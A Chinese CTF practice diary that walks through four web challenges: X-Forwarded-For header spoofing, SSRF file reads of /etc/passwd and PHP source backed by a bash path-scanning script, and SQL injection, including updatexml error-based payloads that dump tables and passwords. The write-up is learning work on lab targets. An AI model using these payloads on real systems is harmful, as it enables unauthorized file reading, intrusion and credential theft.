---
title: "12月week3"
description: "CTF² 靶场刷题周记：Header 伪造绕过、SSRF 任意文件读取与 MySQL 报错注入的完整过程。"
pubDate: 2026-12-20
lang: zh
tags:
  - CTF
  - Web
draft: false
comments: true
---

CTF²靶场开打喵

§ctf2\.dasctf\.com§

### 一、本周学习目标

1. 掌握 Web 信息收集与基础侦察方法（源码、robots、备份、Header）

2. 理解 HTTP 请求篡改与常见 Header 伪造思路

3. 完成 SQL 注入入门（联合查询）及 n 道权限绕过/信息泄露题

4. 养成做题记录习惯（考点 \+ 关键步骤 \+ 踩坑）

### 二、题目记录

#### 题目 1：【MRCTF2020】PYWebsite

- **平台位置**：BUUCTF

- **核心考点**：HTTP Header 伪造（X\-Forwarded\-For 绕过 IP 白名单）

- **难度**：入门/简单

首先打开靶场看到3个连接直接蒙圈

![截屏 2026-12-20 at 16.13.01.png](./december-week3/shot-01.png)

尝试nact连接一下，发现是我唇珠了。直接连接`https://y2334r5otnnj55vdqdi3y5qubm.env.ctf2.wetolink.com:9997/`就好了

![截屏 2026-12-20 at 16.15.48.png](./december-week3/shot-02.png)

打开之后查看源码

![截屏 2026-12-20 at 16.17.29.png](./december-week3/shot-03.png)

发现在\./flag\.php文件中，尝试直接访问

![截屏 2026-12-20 at 16.18.37.png](./december-week3/shot-04.png)

发现“除了我自己”伪造一下请求头，X\-Forwarded\-For

打开bp抓包重放

![截屏 2026-12-20 at 16.22.45.png](./december-week3/shot-05.png)

成功拿到flag，`CTF2{f5d465c4-bc7d-4aea-9c4c-5258aa430a81}`

![截屏 2026-12-20 at 16.23.28.png](./december-week3/shot-06.png)

PS:太卡了，给放到直连里面

![截屏 2026-12-20 at 16.26.43.png](./december-week3/shot-07.png)

#### 题目 2：Try2ReadFlag

- **平台位置**：BUUCTF

- **核心考点**：SSRF / 任意文件读取（url 参数 \+ 伪协议）

- **难度**：中等偏入门，但是思路值困难

![截屏 2026-12-20 at 16.33.51.png](./december-week3/shot-08.png)

打开来平平无奇

![截屏 2026-12-20 at 16.35.54.png](./december-week3/shot-09.png)

翻找一下源码，收集一些信息`Server: openresty`、`X-Powered-By: PHP/7.3.15`

根据题目“read”想到应该是文件读取漏洞来着，尝试找到动态点。

除了有静态资源bootstrap和npm之类的文件



![截屏 2026-12-20 at 16.39.43.png](./december-week3/shot-10.png)

![截屏 2026-12-20 at 16.45.39.png](./december-week3/shot-11.png)

还发现了诸如`?url=`的注入点

```json
href="index.php?url=http://127.0.0.1/1.html"
href="index.php?url=http://127.0.0.1/2.html"
href="index.php?url=http://127.0.0.1/3.html"
```

想起来SSRF的知识点。“利用存在漏洞的Web服务器作为“跳板”，去请求内网或本地敏感资源的安全漏洞”本题的 url 参数不做协议白名单。 传入 `http://127.0.0.1/1.html` 能正常回显，说明服务端会主动发起请求或读取目标。或许 `file://`、`php://` 一类包装器可能同样可用

但是接下来的我就不会了，尝试请求flag

![截屏 2026-12-20 at 16.54.06.png](./december-week3/shot-12.png)

并没有收获。我也不知道具体的flag路径和动态接口是否真正响应/读取到了我需要的文件，还是只是没有回显。不过经过多次请求，发现这好像是依赖一种模版生成的返回值

```html
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>index</title>

  <!-- CSS -->
  <link rel="stylesheet" href="assets/css/bootstrap.css">
  <link rel="stylesheet" href="assets/css/bootstrap-theme.min.css">
  <link rel="stylesheet" href="assets/css/bootstrap-theme.css">
  <link rel="stylesheet" href="assets/css/bootstrap.min.css">

  <link rel="stylesheet" href="assets/js/bootstrap.js">
  <link rel="stylesheet" href="assets/js/npm.js">


</head>

<body>

<div class="container">
  <div class="row clearfix">
    <div class="col-md-12 column">
      <nav class="navbar navbar-default" role="navigation">
        <div class="navbar-header">
          <button type="button" class="navbar-toggle" data-toggle="collapse" data-target="#bs-example-navbar-collapse-1"> <span class="sr-only">Toggle navigation</span><span class="icon-bar"></span><span class="icon-bar"></span><span class="icon-bar"></span></button> <a class="navbar-brand" href="#">Brand</a>
        </div>

        <div class="collapse navbar-collapse" id="bs-example-navbar-collapse-1">
          <ul class="nav navbar-nav">
            <li class="active">
              <a href="#">Link</a>
            </li>
            <li>
              <a href="#">Link</a>
            </li>
            <li class="dropdown">
              <a href="#" class="dropdown-toggle" data-toggle="dropdown">Dropdown<strong class="caret"></strong></a>
              <ul class="dropdown-menu">
                <li>
                  <a href="#">Action</a>
                </li>
                <li>
                  <a href="#">Another action</a>
                </li>
                <li>
                  <a href="#">Something else here</a>
                </li>
                <li class="divider">
                </li>
                <li>
                  <a href="#">Separated link</a>
                </li>
                <li class="divider">
                </li>
                <li>
                  <a href="#">One more separated link</a>
                </li>
              </ul>
            </li>
          </ul>
          <form class="navbar-form navbar-left" role="search">
            <div class="form-group">
              <input type="text" class="form-control" />
            </div> <button type="submit" class="btn btn-default">Submit</button>
          </form>
          <ul class="nav navbar-nav navbar-right">
            <li>
              <a href="#">Link</a>
            </li>
            <li class="dropdown">
              <a href="#" class="dropdown-toggle" data-toggle="dropdown">Dropdown<strong class="caret"></strong></a>
              <ul class="dropdown-menu">
                <li>
                  <a href="#">Action</a>
                </li>
                <li>
                  <a href="#">Another action</a>
                </li>
                <li>
                  <a href="#">Something else here</a>
                </li>
                <li class="divider">
                </li>
                <li>
                  <a href="#">Separated link</a>
                </li>
              </ul>
            </li>
          </ul>
        </div>

      </nav>
      <div class="jumbotron">
        <h1>
          Hello, Ctfer!
        </h1>
      </div>
    </div>
  </div>
  <div class="row clearfix">
    <div class="col-md-4 column">
      <h2>
        Page1
      </h2>

      <p>
        <a class="btn" href="index.php?url=http://127.0.0.1/1.html">View details »</a>
      </p>
    </div>
    <div class="col-md-4 column">
      <h2>
        Page2
      </h2>

      <p>
        <a class="btn" href="index.php?url=http://127.0.0.1/2.html">View details »</a>
      </p>
    </div>
    <div class="col-md-4 column">
      <h2>
        Page3
      </h2>

      <p>
        <a class="btn" href="index.php?url=http://127.0.0.1/3.html">View details »</a>
      </p>
    </div>
  </div>
</div>

</body>
</html>


```

输出显示 `</html>` 之后紧跟着一个完整的 `<!DOCTYPE html>`，`<title>1</title>`，然后是 `Thumbnail label` 之类的正文。可是我还是没办法判读，陷入了没有思路的死胡同了。

尝试读取/etc/passwd，发现可以看到

![截屏 2026-12-20 at 17.03.33.png](./december-week3/shot-13.png)

```html
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>index</title>

  <!-- CSS -->
  <link rel="stylesheet" href="assets/css/bootstrap.css">
  <link rel="stylesheet" href="assets/css/bootstrap-theme.min.css">
  <link rel="stylesheet" href="assets/css/bootstrap-theme.css">
  <link rel="stylesheet" href="assets/css/bootstrap.min.css">

  <link rel="stylesheet" href="assets/js/bootstrap.js">
  <link rel="stylesheet" href="assets/js/npm.js">


</head>

<body>

<div class="container">
  <div class="row clearfix">
    <div class="col-md-12 column">
      <nav class="navbar navbar-default" role="navigation">
        <div class="navbar-header">
          <button type="button" class="navbar-toggle" data-toggle="collapse" data-target="#bs-example-navbar-collapse-1"> <span class="sr-only">Toggle navigation</span><span class="icon-bar"></span><span class="icon-bar"></span><span class="icon-bar"></span></button> <a class="navbar-brand" href="#">Brand</a>
        </div>

        <div class="collapse navbar-collapse" id="bs-example-navbar-collapse-1">
          <ul class="nav navbar-nav">
            <li class="active">
              <a href="#">Link</a>
            </li>
            <li>
              <a href="#">Link</a>
            </li>
            <li class="dropdown">
              <a href="#" class="dropdown-toggle" data-toggle="dropdown">Dropdown<strong class="caret"></strong></a>
              <ul class="dropdown-menu">
                <li>
                  <a href="#">Action</a>
                </li>
                <li>
                  <a href="#">Another action</a>
                </li>
                <li>
                  <a href="#">Something else here</a>
                </li>
                <li class="divider">
                </li>
                <li>
                  <a href="#">Separated link</a>
                </li>
                <li class="divider">
                </li>
                <li>
                  <a href="#">One more separated link</a>
                </li>
              </ul>
            </li>
          </ul>
          <form class="navbar-form navbar-left" role="search">
            <div class="form-group">
              <input type="text" class="form-control" />
            </div> <button type="submit" class="btn btn-default">Submit</button>
          </form>
          <ul class="nav navbar-nav navbar-right">
            <li>
              <a href="#">Link</a>
            </li>
            <li class="dropdown">
              <a href="#" class="dropdown-toggle" data-toggle="dropdown">Dropdown<strong class="caret"></strong></a>
              <ul class="dropdown-menu">
                <li>
                  <a href="#">Action</a>
                </li>
                <li>
                  <a href="#">Another action</a>
                </li>
                <li>
                  <a href="#">Something else here</a>
                </li>
                <li class="divider">
                </li>
                <li>
                  <a href="#">Separated link</a>
                </li>
              </ul>
            </li>
          </ul>
        </div>

      </nav>
      <div class="jumbotron">
        <h1>
          Hello, Ctfer!
        </h1>
      </div>
    </div>
  </div>
  <div class="row clearfix">
    <div class="col-md-4 column">
      <h2>
        Page1
      </h2>

      <p>
        <a class="btn" href="index.php?url=http://127.0.0.1/1.html">View details »</a>
      </p>
    </div>
    <div class="col-md-4 column">
      <h2>
        Page2
      </h2>

      <p>
        <a class="btn" href="index.php?url=http://127.0.0.1/2.html">View details »</a>
      </p>
    </div>
    <div class="col-md-4 column">
      <h2>
        Page3
      </h2>

      <p>
        <a class="btn" href="index.php?url=http://127.0.0.1/3.html">View details »</a>
      </p>
    </div>
  </div>
</div>

</body>
</html>

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin

```

文件信息被拼接在尾部了。可是我该怎么样知道flag的路径呢？

尝试了一下常见的

```text
file://127.0.0.1/var/www/html/flag.php
file:///flag.php
file:///flag
/flag
/flag.txt
/flag.php
/home/flag
/home/ctf/flag
/home/www/flag
/tmp/flag
/tmp/flag.txt
/var/www/html/flag
/var/www/html/f*
/app/flag
/data/flag
./flag
../flag
```

都没有成功，我开始怀疑是不是有waf，但是一路畅通无阻，passwd都能读到。读取一下index\.php

```php
<?php
error_reporting(0);
$url = $_GET['url'];
$input = explode(":", $url)[0];
if ($input == "http" or $input == "file" ){
  $ch = curl_init();
  curl_setopt($ch, CURLOPT_URL, $url);
  curl_setopt($ch, CURLOPT_HEADER, 0);
  curl_exec($ch);
  curl_close($ch);
}

?>
```

发现只允许 http:// 和 file://

写了个脚本来扫

```bash
#!/bin/bash

# ================= 配置区 =================
TARGET="https://g3lle2uahle5favkt4s2uszt2u.env.ctf2.wetolink.com/"          # 改成真实题目URL
PARAM="url"
# =========================================

# 要测试的路径
paths=(
    "/etc/passwd"
    "/proc/self/cwd"
    "/proc/self/cmdline"
    "/proc/self/environ"
    "/flag"
    "/flag.txt"
    "/flag.php"
    "/tmp/flag"
    "/tmp/flag.txt"
    "/var/www/html/flag"
    "/var/www/html/flag.php"
    "/var/www/html/flag.txt"
    "/var/www/html/index.php"
    "/var/www/flag"
    "/var/www/flag.php"
    "/app/flag"
    "/app/flag.txt"
    "/home/www-data/flag"
    "/home/flag"
    "/data/flag"
)

echo "[*] 目标: $TARGET"
echo "[*] 开始测试 file:// ..."
echo

for path in "${paths[@]}"; do
    payload="file://${path}"
    echo "============================================================"
    echo "[+] 尝试: $payload"
    
    # 请求并只显示最后 80 行（因为内容拼在 HTML 后面）
    response=$(curl -s -G --data-urlencode "${PARAM}=${payload}" "$TARGET" --max-time 8)
    
    # 打印最后部分
    echo "$response" | tail -n 80
    echo
    
    # 简单检测是否包含 flag
    if echo "$response" | grep -qiE 'flag\{|ctf\{|dasctf\{|ctf2\{'; then
        echo "!!!! 可能找到 FLAG，请仔细查看上面内容 !!!!"
        echo
    fi
done

echo
echo "[*] 尝试 php://filter (base64) ..."
echo

php_paths=(
    "/var/www/html/index.php"
    "/var/www/html/flag.php"
    "/flag"
    "/flag.php"
)

for path in "${php_paths[@]}"; do
    payload="php://filter/convert.base64-encode/resource=${path}"
    echo "============================================================"
    echo "[+] 尝试: $payload"
    
    response=$(curl -s -G --data-urlencode "${PARAM}=${payload}" "$TARGET" --max-time 8)
    echo "$response" | tail -n 50
    echo
done

echo "[*] 测试结束"
```

读取到file:///var/www/html/flag\.php惊喜发现

```php
<?php
error_reporting(0);

$input = $_POST['input'];
if(preg_match('/cat.+?flag/is', $input)) {
  die("no");
}

if ((substr($input,0,3) == "cat") and (substr($input,-4,4)=="flag")){
  echo system("ls /");
}
```

这说明：

1. 存在 `/var/www/html/flag.php`

2. 它接收 **POST** 参数 `input`

3. 只要 `input` 以 `cat` 开头、以 `flag` 结尾，并且**不匹配**正则 `cat.+?flag`，就会执行 `ls /`

踏破铁鞋无觅处 得来全不费功夫啊，哈哈哈哈哈哈哈哈哈哈哈哈哈哈哈哈哈哈哈哈哈哈哈哈哈哈哈哈哈哈哈

可是post怎么传，无法直接用 gopher 发 POST（index\.php过滤了），这下又难了。

不过`flag.php`在 /www/html/里面，没必要从内部访问嘛，直接用curl传post，对/flag\.php即可

```php
curl -s -X POST -d "input=catflag" "https://lf6w5xduqeon25sj64yx4on2qe.env.ctf2.wetolink.com/flag.php" --max-time 10 | tail -30
```

因为打了1h了，所以靶机地址变了，补药在意，屑屑。

拿到目录

```bash
F1agg_f1ag
bin
boot
dev
etc
home
lib
lib64
media
mnt
opt
proc
root
run
sbin
srv
start.sh
sys
tmp
usr
var
var% 
```

发现F1agg\_f1ag

读取即可CTF2\{6a8a9b3d\-0d69\-42d1\-a71a\-393bdc289a3f\}

![截屏 2026-12-20 at 17.46.00.png](./december-week3/shot-14.png)

太焦灼了，做累了💤，做出来觉得自己屌爆了，ARU±±±±！！！

后续，发现访问?url=file:///proc/1/cmdline也是好的，查看容器启动脚本，在bin/bash/start\.sh，访问得到

```bash
#!/bin/bash echo $FLAG > /F1agg_f1ag export FLAG=not_here FLAG=not_here service apache2 restart tail -f /var/log/apache2/error.log
```

直接得到/F1agg\_f1ag，我去，还能这么做。小本本记下来了，直接查看容器启动脚本\.\.\.\.\.可以\.\.\.\.拿到\.\.\.芙拉格

##### ps：容器知识点

**容器 / Docker 场景下的高价值文件：**

#### **题目 3：**\[极客大挑战 2019\]EasySQL

- **平台位置**：BUUCTF

- **核心考点**：SQL 注入（万能密码）

- **难度**：简单

- **解题关键步骤**：

万能密码即可

username=admin'or'1'='1\&password=1145141919810'or'1'='1

#### **题目 4：\[SUCTF 2019\]EasySQL**

- **平台位置**：BUUCTF

- **核心考点**：SQL 注入

- **难度**：简单

- **解题关键步骤**：

好想用sqlmap

![截屏 2026-12-20 at 18.21.51.png](./december-week3/shot-15.png)

先探测一下表单

1 GET → https://bmni2kabm3lpihynfj7kwq35gi\.env\.ctf2\.wetolink\.com/check\.php

`username`text

`password`text

即https://bmni2kabm3lpihynfj7kwq35gi\.env\.ctf2\.wetolink\.com/check\.php?username=1\&password=1

发现数据库：MySQL（存在 UPDATEXML 报错注入）

使用紧凑型 OR \+ UPDATEXML 成功触发报错，并确认当前数据库为 geek（?username=1' or updatexml\(1,concat\(0x7e,database\(\)\),1\)\-\- \&password=1）拿到（XPATH syntax error: '\~geek'）

##### 知识点 **常见注入类型**

**本题使用的报错注入函数（MySQL）**

- `updatexml()`：最常用

- `extractvalue()`

- `floor()` 报错（老方法）

`updatexml()` 语法：

SQL

```text
updatexml(XML_document, XPath_string, new_value)
```

当 XPath 路径不符合规范时会报错，并把查询结果带入报错信息中。

**当前数据库：**

SQL

```text
geek
```

获取所有表名

**Payload：**

Http

```text
?username=1' or updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema=database())),1)-- &password=1
```

**知识点：**

- `information_schema.tables`：存储所有表信息的系统库

- `table_schema=database()`：只查当前数据库的表

- `group_concat()`：把多行结果合并成一行（报错注入一次只能回显有限长度）

**结果：**

文本

```text
geekuser,l0ve1ysq1
```

**数据表：**

- `geekuser`

- `l0ve1ysq1`

获取指定表的字段名

以 `l0ve1ysq1` 表为例：

**Payload：**

Http

```text
?username=1' or updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='l0ve1ysq1')),1)-- &password=1
```

**知识点：**

- `information_schema.columns`：存储字段信息

- 如果表名是变量，注意大小写（MySQL 在 Linux 下表名区分大小写）

**结果：**

文本

```text
id,username,password
```

**表结构：**

获取flag

```bash
?username=1' or updatexml(1,concat(0x7e,(select password from l0ve1ysq1 where username='flag')),1)-- &password=1
```

```bash
l0ve1ysq1.username = 'cl4y,glzjin,Z4cHAr7zCr,0xC4m3l,Ayrain,Akko,fouc5,fouc5,fouc5,fouc5,fouc5,fouc5,fouc5,fouc5,leixiao,flag'
l0ve1ysq1.password = 'wo_tai_nan_le,glzjin_wants_a_girlfriend,biao_ge_dddd_hm,linux_chuang_shi_ren,a_rua_rain,yan_shi_fu_de_mao_bo_he,cl4y,di_2_kuai_fu_ji,di_3_kuai_fu_ji,di_4_kuai_fu_ji,di_5_kuai_fu_ji,di_6_kuai_fu_ji,di_7_kuai_fu_ji,di_8_kuai_fu_ji,Syc_san_da_hacker,CTF2{a3a83288-e276-4a0a-98cb-130a56b84e04}'
```

拿到flag CTF2\{a3a83288\-e276\-4a0a\-98cb\-130a56b84e04\}

##### 进阶知识点补充

1. **报错注入长度限制**

- `updatexml` 一次大约只能回显 32 字符左右

- 解决方法：使用 `substr()` / `left()` / `right()` 分段提取

- SQL

```text
substr((select password from l0ve1ysq1 limit 0,1),1,30)
```

2. **常用系统库**

3. **注释符总结**

- `-- +`（推荐，空格或 `%20`）

- `--%0a`

- `#`

- `/**/`

4. **绕过空格（如果被过滤）**

SQL

```text
/**/or/**/updatexml(1,concat(0x7e,database()),1)-- 
```

或使用 `%0a`、`%09`、`%0b` 等空白字符替代。
